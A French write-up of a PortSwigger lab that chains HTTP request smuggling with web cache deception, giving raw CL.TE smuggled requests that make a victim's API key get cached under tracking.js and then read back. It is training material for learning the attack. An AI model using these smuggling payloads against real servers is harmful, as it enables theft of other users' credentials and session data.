---
icon: right-left
---

# Déception du cache web via request smuggling

### Exploiting HTTP request smuggling to perform web cache deception

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception" %}

Ce laboratoire met en scène un serveur frontal et un serveur d’arrière-plan. Le serveur frontal ne prend pas en charge le _chunked encoding_ et met en cache certaines ressources statiques.

L’objectif est de réaliser une attaque de _request smuggling_ afin que la requête suivante envoyée par une victime provoque l’enregistrement de sa clé API dans le cache. Ensuite, il faudra récupérer cette clé API depuis le cache et la soumettre pour valider le lab.\
Il est nécessaire d’attendre **30 secondes** après avoir accédé au lab avant d’essayer de piéger la victime.

On peut se connecter à son propre compte avec : **wiener:peter**

#### **Notes**

* Même si le lab supporte HTTP/2, la solution repose sur des techniques réalisables uniquement en HTTP/1. Il est possible de changer le protocole dans Burp Repeater depuis la section _Request attributes_ de l’Inspector.
* Le laboratoire simule l’activité d’un utilisateur victime. Toutes les quelques requêtes POST envoyées par l’attaquant, la victime effectuera la sienne. Il est parfois nécessaire de répéter l’attaque pour synchroniser correctement l’enchaînement.

#### **Analyse du comportement**

Dans le panneau _My account_, on dispose de sa propre clé API.

<figure><img src="../../.gitbook/assets/{27ED4ED1-1CA7-4A7D-8E19-E44EB1411C8C}.png" alt=""><figcaption></figcaption></figure>

On observe que le fichier `tracking.js` est mis en cache pendant **30 secondes**.

<figure><img src="../../.gitbook/assets/{718A07ED-FD8B-40BF-88C3-D1DBF8044AE6}.png" alt=""><figcaption></figcaption></figure>

#### **Test initial**

En envoyant la requête malformée suivante :

```http
POST / HTTP/1.1
Host: 0afb0023044a8040803d4efb00e3009b.web-security-academy.net
Content-Length: 35
Transfer-Encoding: chunked

0

GET /error HTTP/1.1
Test: A
```

On obtient bien une réponse **404**, ce qui confirme le comportement exploitable.

<figure><img src="../../.gitbook/assets/{ECE9AB42-5F91-41E3-9C65-F42C0F73B745}.png" alt=""><figcaption></figcaption></figure>

#### **Smuggling ciblé vers /my-account**

On prépare ensuite une requête smuggled visant `/my-account` :

```http
POST / HTTP/1.1
Host: 0afb0023044a8040803d4efb00e3009b.web-security-academy.net
Content-Length: 38
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
Test: A
```

Lorsque la victime envoie sa propre requête après notre injection, la réponse contenant **sa clé API** est stockée dans le cache à la place du fichier `tracking.js`.

#### **Résultat**

En chargeant ensuite la ressource mise en cache, on voit apparaître la clé API de l’administrateur :

```
Your API Key is: WiH6ND6YwY5ISnCFYbKbTKFRwFF4VXnk
```

<figure><img src="../../.gitbook/assets/{C82E9E26-D383-4D26-B1A0-EF2A836FD52A}.png" alt=""><figcaption></figcaption></figure>
